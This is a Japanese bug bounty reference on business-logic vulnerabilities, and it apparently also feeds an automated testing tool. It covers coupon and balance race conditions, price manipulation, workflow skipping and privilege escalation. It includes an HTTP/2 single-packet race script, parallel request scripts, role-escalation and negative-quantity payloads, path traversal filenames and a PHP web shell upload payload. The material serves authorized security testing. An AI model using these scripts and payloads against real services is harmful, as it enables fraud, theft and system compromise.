# ビジネスロジック脆弱性パターンリファレンス

ビジネスロジック脆弱性はスキャナでは検出できず、人間 (またはAIエージェント) の
推論によってのみ発見できる。報奨金が高額になる傾向があり、
バグバウンティで最も価値の高い脆弱性クラスの一つ。

---

## 1. レースコンディション

### 1A. クーポン/プロモーションコード二重適用

**脆弱性パターン:**

```
正常フロー:
1. POST /api/cart/apply-coupon {"code": "SAVE50"}
2. サーバ: クーポンの使用済みフラグを確認 → 未使用 → 適用 → 使用済みにマーク
3. レスポンス: {"discount": 50, "total": 50}

レースコンディション:
1. 同一クーポンコードで同時に10リクエスト送信
2. 全リクエストが「未使用」の状態を読み取る (TOCTOU)
3. 全リクエストが割引を適用
4. 結果: 50%割引が10回適用 → 500%割引 → 無料 + 返金
```

**HTTP リクエスト例:**

```http
POST /api/cart/apply-coupon HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ...
Content-Type: application/json

{"code": "SAVE50", "cart_id": "cart_abc123"}
```

**HTTP/2 Single-Packet Attack (最新テクニック):**

HTTP/2 では複数のリクエストを単一のTCPパケットに収めることで、
サーバ側でほぼ同時に処理させることができる。
従来のマルチスレッド手法より遥かに高い成功率。

```python
import h2.connection
import h2.config
import socket
import ssl

def http2_single_packet_attack(
    host: str,
    port: int,
    requests: list,  # [(method, path, headers, body), ...]
) -> list:
    """HTTP/2 single-packet attack: 複数リクエストを1パケットで送信"""

    # TLS + HTTP/2 接続
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(['h2'])
    sock = socket.create_connection((host, port))
    sock = ctx.wrap_socket(sock, server_hostname=host)

    config = h2.config.H2Configuration(client_side=True)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    # 全リクエストのフレームを作成 (まだ送信しない)
    stream_ids = []
    all_data = b""

    for method, path, headers, body in requests:
        stream_id = conn.get_next_available_stream_id()
        stream_ids.append(stream_id)

        req_headers = [
            (':method', method),
            (':path', path),
            (':scheme', 'https'),
            (':authority', host),
        ] + list(headers.items())

        conn.send_headers(stream_id, req_headers)
        if body:
            conn.send_data(stream_id, body.encode(), end_stream=True)
        else:
            conn.send_headers(stream_id, req_headers, end_stream=True)

    # 全フレームを単一のsendall()で送信 (single-packet)
    sock.sendall(conn.data_to_send())

    # レスポンス受信
    responses = {}
    while len(responses) < len(requests):
        data = sock.recv(65535)
        events = conn.receive_data(data)
        for event in events:
            if hasattr(event, 'stream_id') and hasattr(event, 'data'):
                responses[event.stream_id] = event.data

        sock.sendall(conn.data_to_send())

    sock.close()
    return responses
```

**curl での並列リクエスト (簡易手法):**

```bash
#!/bin/bash
# 20並列でクーポン適用リクエストを送信
TARGET="https://target.example.com/api/cart/apply-coupon"
TOKEN="Bearer eyJ..."
BODY='{"code":"SAVE50","cart_id":"cart_abc123"}'

for i in $(seq 1 20); do
  curl -s -X POST "$TARGET" \
    -H "Authorization: $TOKEN" \
    -H "Content-Type: application/json" \
    -d "$BODY" &
done
wait
```

**Python asyncio での並列リクエスト:**

```python
import asyncio
import aiohttp

async def race_condition_test(
    url: str,
    headers: dict,
    body: dict,
    concurrency: int = 20,
) -> list:
    """レースコンディションテスト (asyncio)"""

    results = []

    async def send_request(session, i):
        async with session.post(url, json=body, headers=headers) as resp:
            data = await resp.json()
            results.append({
                "request_id": i,
                "status": resp.status,
                "body": data,
            })

    async with aiohttp.ClientSession() as session:
        # 全リクエストを同時に発火
        tasks = [send_request(session, i) for i in range(concurrency)]
        await asyncio.gather(*tasks)

    return results

# 使用例
results = asyncio.run(race_condition_test(
    url="https://target.example.com/api/cart/apply-coupon",
    headers={"Authorization": "Bearer eyJ...", "Content-Type": "application/json"},
    body={"code": "SAVE50", "cart_id": "cart_abc123"},
    concurrency=20,
))

# 成功回数を確認
success_count = sum(1 for r in results if r["status"] == 200)
print(f"[*] {success_count}/{len(results)} requests succeeded")
if success_count > 1:
    print("[!] Race condition confirmed: coupon applied multiple times")
```

### 1B. 残高/ポイント操作 (同時引き出し)

```
脆弱性パターン:
- 残高: $100
- 同時に $80 の引き出しを2回実行
- 両方とも残高チェック時点で $100 ≥ $80 → OK
- 結果: $160 引き出し (残高: -$60)
```

```http
# 並列で送信
POST /api/wallet/withdraw HTTP/1.1
Content-Type: application/json
Authorization: Bearer eyJ...

{"amount": 80, "destination": "external_account_123"}
```

```
テストパターン:
1. ウォレット間の自己送金 (A→B, A→B を同時)
2. ポイント→現金変換の同時実行
3. ギフトカード残高の同時使用
4. サブスクリプション料金の同時適用 (二重課金の逆パターン)
```

### 1C. いいね/投票の重複

```http
# 同時に送信
POST /api/posts/12345/like HTTP/1.1
Authorization: Bearer eyJ...

# 20並列で送信 → いいね数が20増加 (通常は1が上限)
```

```
影響:
- コンテストの投票操作
- レビュー/評価の操作
- フォロワー数の水増し
- ランキングの操作
```

### 1D. アカウント作成のレースコンディション

```
脆弱性パターン:
- 「1つのメールアドレスにつき1アカウント」の制約
- 同じメールで同時にアカウント作成リクエスト
- 両方とも「メール未登録」と判定 → 2アカウント作成
- 結果: パスワードリセットが片方にしか送られない → アカウント乗っ取り

テスト:
POST /api/auth/register
{"email": "test@example.com", "password": "pass1"}

POST /api/auth/register  (同時)
{"email": "test@example.com", "password": "pass2"}
```

---

## 2. 価格操作

### 2A. 負の数量

```http
# 通常リクエスト
POST /api/cart/add HTTP/1.1
Content-Type: application/json

{"product_id": 1, "quantity": 1, "price": 100}

# 攻撃: 負の数量
POST /api/cart/add HTTP/1.1
Content-Type: application/json

{"product_id": 1, "quantity": -1, "price": 100}
# → 合計: -$100 (返金)
```

```
テストパターン:
- quantity: -1, -100, -0.01
- quantity: 0 (ゼロ)
- quantity: 0.001 (小数)
- quantity: 999999999 (整数オーバーフロー)
- quantity: "1e308" (浮動小数点最大値)
- quantity: NaN, Infinity, -Infinity
```

### 2B. 0円決済

```http
# 価格をクライアントサイドで指定できる場合
POST /api/orders HTTP/1.1
Content-Type: application/json

{
  "items": [{"id": 1, "quantity": 1}],
  "total": 0,
  "currency": "USD"
}

# 割引を100%に設定
POST /api/cart/apply-discount HTTP/1.1
Content-Type: application/json

{"discount_percent": 100}
{"discount_amount": 99999}
```

```
テストパターン:
- total: 0
- total: 0.00
- total: -1
- price_override: 0
- amount: "" (空文字)
- amount: null
- シッピング料金のみで商品無料
- ギフトカード残高を超える注文 → 差額0
```

### 2C. 通貨変換の丸め誤差

```
脆弱性パターン:
- USD → JPY: 1 USD = 150 JPY
- 0.004 USD → 0.6 JPY → 切り上げで 1 JPY
- 1 JPY → USD: 0.0067 USD → 切り上げで 0.01 USD
- 0.004 USD → 1 JPY → 0.01 USD (2.5倍の利益)
- これを10,000回繰り返す → $40 → $100
```

```http
# 小額送金を大量に実行
POST /api/transfer HTTP/1.1
Content-Type: application/json

{
  "from_currency": "USD",
  "to_currency": "JPY",
  "amount": 0.004,
  "recipient": "self_account_jpy"
}

# 逆変換
POST /api/transfer HTTP/1.1
Content-Type: application/json

{
  "from_currency": "JPY",
  "to_currency": "USD",
  "amount": 1,
  "recipient": "self_account_usd"
}
```

### 2D. 割引の積み重ね

```http
# クーポン1
POST /api/cart/apply-coupon
{"code": "WELCOME10"}  # 10% off

# クーポン2 (本来は排他的)
POST /api/cart/apply-coupon
{"code": "SUMMER20"}   # 20% off

# クーポン3
POST /api/cart/apply-coupon
{"code": "LOYALTY15"}  # 15% off

# 合計割引: 45% (意図された最大: 20%)
```

```
テストパターン:
- 同一クーポンの複数回適用
- 異なるクーポンの積み重ね
- 期限切れクーポンの適用
- 他人のクーポン/紹介コードの使用
- クーポン適用後にカート内容を変更
- クーポン適用後に数量を増加
```

### 2E. 税計算の不整合

```
脆弱性パターン:
- 税込み表示の商品を税抜きで購入
- 税率変更 (国/地域の変更) で合計が下がる
- 非課税商品としての購入

テスト:
1. 配送先を税率0%の地域に設定 → 注文 → 配送先を変更
2. 法人アカウントで非課税購入 → 個人利用
3. 税計算のタイミング (カート追加時 vs 決済時) の不一致を悪用
```

---

## 3. ワークフロー操作

### 3A. ステップスキップ

```
正常ワークフロー:
Step 1: カートに商品追加 (POST /api/cart/add)
Step 2: 配送先入力 (POST /api/checkout/shipping)
Step 3: 支払い情報入力 (POST /api/checkout/payment)
Step 4: 注文確認 (POST /api/checkout/confirm)
Step 5: 注文完了 (POST /api/orders)

攻撃: Step 3 (支払い) をスキップして Step 5 に直接リクエスト
```

```http
# Step 3 をスキップして直接注文
POST /api/orders HTTP/1.1
Content-Type: application/json
Authorization: Bearer eyJ...

{
  "cart_id": "cart_abc123",
  "shipping_address_id": "addr_1",
  "payment_method_id": null
}
```

```
他のスキップパターン:
- メール確認をスキップしてアカウント有効化
- 2FA (MFA) をスキップしてログイン完了
- 承認ワークフローをスキップして直接公開
- 本人確認 (KYC) をスキップして出金
- 利用規約同意をスキップして利用開始
```

### 3B. 順序変更

```
脆弱性パターン:
- 承認者のレビュー前に実行を強制
- 管理者の承認前に支払いを実行
- レビュー待ちのコンテンツを公開状態に変更

テスト:
1. 承認APIのエンドポイントを直接呼び出し
   POST /api/requests/123/approve  (承認者でないアカウントで)
2. 実行APIを承認前に呼び出し
   POST /api/requests/123/execute  (ステータスが "pending_approval" の時)
```

```http
# 承認前に実行
POST /api/payouts/456/execute HTTP/1.1
Authorization: Bearer eyJ...user_token
Content-Type: application/json

{"confirm": true}

# 期待: 403 (承認されていない)
# 脆弱: 200 (未承認のまま実行された)
```

### 3C. 状態遷移の不正

```
正常な状態遷移:
draft → submitted → approved → completed
draft → submitted → rejected → (end)
completed → (end, 変更不可)

攻撃:
- rejected → approved (拒否された申請を承認状態に)
- completed → draft (完了した注文をドラフトに戻して変更)
- cancelled → active (キャンセル済みを再有効化)
```

```http
# キャンセル済み注文の再有効化
PATCH /api/orders/789 HTTP/1.1
Content-Type: application/json
Authorization: Bearer eyJ...

{"status": "active"}

# 返金済み注文の状態変更
PATCH /api/orders/789 HTTP/1.1
Content-Type: application/json

{"status": "shipped"}
```

```
テストすべき状態遷移:
1. 全ての「最終状態」から他の状態への遷移を試みる
2. 逆方向の遷移 (completed → pending) を試みる
3. 状態をスキップする遷移 (draft → completed) を試みる
4. 存在しない状態への遷移 (status: "super_admin") を試みる
5. 状態フィールドを空にする (status: "", status: null) を試みる
```

---

## 4. 権限エスカレーション

### 4A. 自分を管理者に招待

```http
# 招待API
POST /api/organizations/org_001/invitations HTTP/1.1
Authorization: Bearer eyJ...member_token
Content-Type: application/json

{
  "email": "attacker@example.com",
  "role": "admin"
}

# テストパターン:
# - 一般メンバーが admin ロールで招待を作成
# - 一般メンバーが owner ロールで招待を作成
# - 招待リンクの role パラメータを変更
#   /invite?token=abc123&role=admin
```

### 4B. ロール変更

```http
# 自分のプロフィール更新で role を変更
PUT /api/users/me HTTP/1.1
Content-Type: application/json
Authorization: Bearer eyJ...

{
  "name": "Normal User",
  "role": "admin"
}

# PATCH で特定フィールドのみ変更
PATCH /api/users/me HTTP/1.1
Content-Type: application/json

{"role": "super_admin"}
{"is_admin": true}
{"permissions": ["all"]}
{"user_type": "staff"}
{"group_id": 1}  # 管理者グループ
```

```
テストパターン:
- role: "admin", "administrator", "super_admin", "root", "staff"
- is_admin: true, 1, "true", "yes"
- permissions: ["*"], ["admin:*"], ["all"]
- type: "admin", "internal", "staff"
- level: 0, 999, -1
- group: "admins", "staff", "internal"
```

### 4C. 組織間の水平移動

```http
# 別組織のリソースへのアクセス
GET /api/organizations/org_002/settings HTTP/1.1
Authorization: Bearer eyJ...org001_member_token

# 別組織へのメンバー追加
POST /api/organizations/org_002/members HTTP/1.1
Authorization: Bearer eyJ...org001_admin_token
Content-Type: application/json

{"email": "attacker@example.com", "role": "admin"}
```

### 4D. 権限チェックのバイパス手法

```
1. HTTPメソッド変更:
   GET → POST, POST → PUT, PUT → PATCH
   一部のフレームワークはメソッドごとに異なるミドルウェアを適用

2. パス正規化:
   /admin/users → /Admin/Users (大小混在)
   /admin/users → /admin/./users (ドットセグメント)
   /admin/users → /admin%2fusers (URLエンコード)
   /admin/users → //admin/users (ダブルスラッシュ)

3. Content-Type 変更:
   application/json → application/x-www-form-urlencoded
   → multipart/form-data → text/xml

4. ヘッダー操作:
   X-Original-URL: /admin/users
   X-Rewrite-URL: /admin/users
   X-Forwarded-For: 127.0.0.1 (内部IP偽装)
   X-Custom-IP-Authorization: 127.0.0.1
```

---

## 5. 機能の悪用

### 5A. 招待リンクの使い回し

```http
# 招待リンク
GET /invite/accept?token=abc123def456 HTTP/1.1

# テスト:
# 1. 招待を承諾した後、再度同じリンクでアクセス
#    → 別のアカウントでも承諾可能か
# 2. 招待リンクのトークンを列挙 (予測可能か)
#    abc123def456 → abc123def457?
# 3. 有効期限チェック
#    期限切れの招待リンクで承諾可能か
# 4. 使用回数制限
#    同一リンクで10人が承諾可能か
# 5. ロール固定
#    /invite/accept?token=abc123&role=admin
#    role パラメータの変更で権限昇格
```

### 5B. リファラル報酬の自己循環

```
脆弱性パターン:
- ユーザーAがリファラルリンクを生成
- ユーザーA自身がそのリンクで新規登録 (別メールで)
- ユーザーAにリファラル報酬が付与
- 新規アカウントでもリファラルリンクを生成 → 循環

テスト:
1. 自分のリファラルリンクで自分を招待
2. 同一IPアドレスからの複数登録
3. 同一デバイスフィンガープリントからの登録
4. 使い捨てメールでの大量登録
5. リファラル報酬の上限チェック
```

### 5C. ファイルアップロードの悪用

```http
# サイズ無制限
POST /api/upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="huge.bin"
Content-Type: application/octet-stream

[10GB のデータ]
------Boundary--

# 形式チェック不備
------Boundary
Content-Disposition: form-data; name="file"; filename="shell.php.jpg"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------Boundary--

# ファイル名操作
Content-Disposition: form-data; name="file"; filename="../../../etc/passwd"
Content-Disposition: form-data; name="file"; filename="..%2f..%2f..%2fetc%2fpasswd"

# Content-Type 偽装
Content-Disposition: form-data; name="file"; filename="malware.exe"
Content-Type: image/png
```

```
ファイルアップロードテスト項目:
- サイズ制限の確認 (1MB, 10MB, 100MB, 1GB)
- 許可される拡張子の確認 (.php, .jsp, .aspx, .py, .sh, .svg, .html)
- MIME type チェックの有無
- ファイルの実行可能性 (アップロード先URLでの実行)
- パストラバーサル (ファイル名に ../)
- Null バイトインジェクション (shell.php%00.jpg)
- アップロード先URLの予測可能性
- 既存ファイルの上書き可能性
- SVGを利用した XSS (<svg onload="alert(1)">)
- ZIP bomb / decompression bomb
```

### 5D. パスワードリセットトークンの予測可能性

```
テスト手法:

1. トークンの分析
   - 複数のパスワードリセットトークンを取得
   - エントロピーの分析 (ランダム性の確認)
   - パターンの有無 (タイムスタンプベース, シーケンシャル)

2. トークンの再利用
   - 使用済みトークンの再利用可能性
   - 複数のリセットリクエスト → 古いトークンの有効性

3. トークンの漏洩
   - Refererヘッダーに含まれるか
   - HTTPログに記録されるか
   - メールの平文送信

4. タイミング攻撃
   - 有効なトークン vs 無効なトークンのレスポンス時間差

5. ブルートフォース
   - トークンの長さと文字種
   - レート制限の有無
   - トークンの有効期限
```

```python
# トークンの予測可能性テスト
import requests
import time

tokens = []
for i in range(20):
    resp = requests.post(
        "https://target.example.com/api/auth/forgot-password",
        json={"email": f"test{i}@example.com"}
    )
    # メールからトークンを取得 (テストアカウント)
    token = get_token_from_email(f"test{i}@example.com")
    tokens.append({
        "timestamp": time.time(),
        "token": token,
        "length": len(token),
        "charset": detect_charset(token),
    })

# 分析
for i in range(1, len(tokens)):
    diff = int(tokens[i]["token"], 16) - int(tokens[i-1]["token"], 16)
    print(f"Token diff: {diff}, Time diff: {tokens[i]['timestamp'] - tokens[i-1]['timestamp']:.3f}s")
```

### 5E. サブスクリプション/トライアルの悪用

```
テストパターン:
1. 無料トライアルの繰り返し
   - アカウント削除 → 同じメールで再登録 → 新トライアル
   - 別メールで登録 → 同一支払い方法
   - ファミリープランの無限招待

2. プラン変更の悪用
   - 上位プラン→下位プランへのダウングレード時、機能が残る
   - 月額→年額変更時の日割り計算の誤り
   - プラン変更中の課金タイミングの隙間

3. キャンセル後のアクセス
   - サブスクリプションキャンセル後もAPIアクセス可能
   - 課金は停止するがサービスは継続
   - グレースピリオド (猶予期間) の悪用
```

---

## 6. 検出ロジック (仮説エンジン用)

### 6A. 状態変更エンドポイントの特定

```python
def identify_state_changing_endpoints(request_log: list) -> list:
    """状態変更を行うエンドポイントを特定"""

    candidates = []

    for entry in request_log:
        method = entry.get("method", "").upper()
        url = entry.get("url", "")
        body = entry.get("body", {})

        # POST/PUT/PATCH/DELETE は状態変更の可能性
        if method in ("POST", "PUT", "PATCH", "DELETE"):
            # ビジネスロジック関連のパス
            business_paths = [
                r'/api/.*/(order|purchase|buy|checkout|pay)',
                r'/api/.*/(transfer|send|withdraw|deposit)',
                r'/api/.*/(apply|redeem|claim|use)',
                r'/api/.*/(approve|reject|cancel|confirm)',
                r'/api/.*/(invite|join|leave|remove)',
                r'/api/.*/(upgrade|downgrade|subscribe|unsubscribe)',
                r'/api/.*/(vote|like|follow|rate|review)',
                r'/api/.*/(upload|export|import|download)',
                r'/api/.*/(create|update|delete|archive)',
            ]

            for pattern in business_paths:
                if re.search(pattern, url, re.IGNORECASE):
                    candidates.append({
                        "url": url,
                        "method": method,
                        "pattern": pattern,
                        "body_params": list(body.keys()) if isinstance(body, dict) else [],
                        "test_types": classify_business_logic_tests(url, body),
                    })

    return candidates
```

### 6B. 金銭・数量パラメータの特定

```python
MONETARY_PARAMS = [
    # 金額
    "amount", "total", "subtotal", "price", "cost", "fee",
    "discount", "tax", "tip", "charge", "credit", "debit",
    "balance", "payment", "payout", "refund",

    # 数量
    "quantity", "qty", "count", "units", "number",

    # 割合
    "percent", "percentage", "rate", "ratio",
    "discount_percent", "tax_rate", "commission_rate",

    # 通貨
    "currency", "currency_code",

    # コード
    "coupon", "coupon_code", "promo", "promo_code",
    "voucher", "gift_card", "referral_code",
]

def identify_monetary_params(body: dict) -> list:
    """金銭・数量に関わるパラメータを特定"""
    found = []
    for key in body.keys():
        key_lower = key.lower()
        if any(param in key_lower for param in MONETARY_PARAMS):
            found.append({
                "param": key,
                "value": body[key],
                "type": "monetary" if any(m in key_lower for m in ["amount", "total", "price", "cost", "fee", "payment"]) else "quantity",
                "tests": [
                    "negative_value",
                    "zero_value",
                    "overflow_value",
                    "float_precision",
                    "race_condition",
                ],
            })
    return found
```

### 6C. マルチステップワークフローの特定

```python
def identify_workflow(request_log: list) -> list:
    """リクエストログからマルチステップワークフローを特定"""

    # 同一セッション内で順序付きのリクエストパターンを検出
    workflows = []

    # よくあるワークフローパターン
    known_workflows = [
        {
            "name": "checkout",
            "steps": [
                r'POST .*/cart/add',
                r'POST .*/checkout/shipping',
                r'POST .*/checkout/payment',
                r'POST .*/checkout/confirm',
                r'POST .*/orders',
            ],
        },
        {
            "name": "registration",
            "steps": [
                r'POST .*/auth/register',
                r'POST .*/auth/verify-email',
                r'POST .*/profile/setup',
            ],
        },
        {
            "name": "password_reset",
            "steps": [
                r'POST .*/auth/forgot-password',
                r'GET .*/auth/reset-password\?token=',
                r'POST .*/auth/reset-password',
            ],
        },
        {
            "name": "approval_flow",
            "steps": [
                r'POST .*/requests',
                r'POST .*/requests/.*/submit',
                r'POST .*/requests/.*/approve',
                r'POST .*/requests/.*/execute',
            ],
        },
    ]

    for workflow in known_workflows:
        steps_found = []
        for entry in request_log:
            req = f"{entry['method']} {entry['url']}"
            for step_pattern in workflow["steps"]:
                if re.search(step_pattern, req):
                    steps_found.append(step_pattern)

        if len(steps_found) >= 2:
            workflows.append({
                "name": workflow["name"],
                "steps_found": steps_found,
                "total_steps": len(workflow["steps"]),
                "skip_test_targets": [
                    s for s in workflow["steps"] if s not in steps_found
                ],
            })

    return workflows
```

---

## 7. 報奨金の傾向

### レースコンディション

```
クーポン/割引の二重適用:       $1,000 - $10,000
残高操作 (実際の金銭被害):     $5,000 - $25,000
投票/いいね操作:               $500 - $3,000
アカウント作成のレース:        $1,000 - $5,000
```

### 価格操作

```
0円決済 / 無料購入:            $5,000 - $25,000
負の数量による返金:            $3,000 - $15,000
通貨変換の丸め誤差:            $2,000 - $10,000
割引の積み重ね:                $1,000 - $8,000
```

### ワークフロー操作

```
支払いスキップ:                $5,000 - $20,000
2FAバイパス:                   $3,000 - $15,000
承認ワークフローのスキップ:     $2,000 - $10,000
```

### 権限エスカレーション

```
管理者への昇格:                $5,000 - $25,000
テナント間アクセス:            $5,000 - $20,000
ロール変更:                    $2,000 - $10,000
```

### 報告のコツ

```
1. ビジネスインパクトを具体的数値で示す
   BAD:  "攻撃者は割引を複数回適用できます"
   GOOD: "攻撃者は$100の商品を$0で購入できます。
          1日あたり推定$50,000の損失が発生する可能性があります"

2. 再現手順を明確にする
   - 2つのアカウント (攻撃者/被害者) を用意
   - ステップバイステップで再現
   - 成功/失敗のスクリーンショット

3. 影響範囲を示す
   - 全ユーザーが影響を受けるか
   - 特定の条件が必要か
   - 自動化可能か

4. 修正方法を提案する
   - 楽観的ロック (optimistic locking)
   - サーバサイドでの価格計算
   - ワークフローのステート管理
```

---

## 8. ビジネスロジック脆弱性のチェックリスト

```
レースコンディション:
□ クーポン/プロモコードの二重適用テスト (20並列)
□ 残高/ポイントの同時引き出しテスト
□ いいね/投票の重複テスト
□ アカウント作成のレースコンディションテスト
□ HTTP/2 single-packet attack を使用したテスト

価格操作:
□ 負の数量テスト (quantity: -1)
□ ゼロ金額テスト (total: 0, price: 0)
□ 整数オーバーフロー/アンダーフローテスト
□ 浮動小数点精度テスト
□ 通貨変換の丸め誤差テスト
□ 複数割引の積み重ねテスト
□ 税計算の不整合テスト

ワークフロー操作:
□ 全ステップのスキップテスト (各ステップを飛ばして次へ)
□ 順序変更テスト (逆順でリクエスト)
□ 状態遷移の不正テスト (全状態ペアの遷移を試行)
□ 最終状態からの遷移テスト

権限エスカレーション:
□ ロール変更テスト (PUT/PATCH で role フィールド)
□ 招待APIの権限テスト
□ 組織間のアクセステスト
□ HTTPメソッド変更でのバイパステスト
□ パス正規化によるバイパステスト

機能の悪用:
□ 招待リンクの再利用テスト
□ リファラル報酬の自己循環テスト
□ ファイルアップロードの制限テスト
□ パスワードリセットトークンの予測可能性テスト
□ サブスクリプション/トライアルの悪用テスト
```
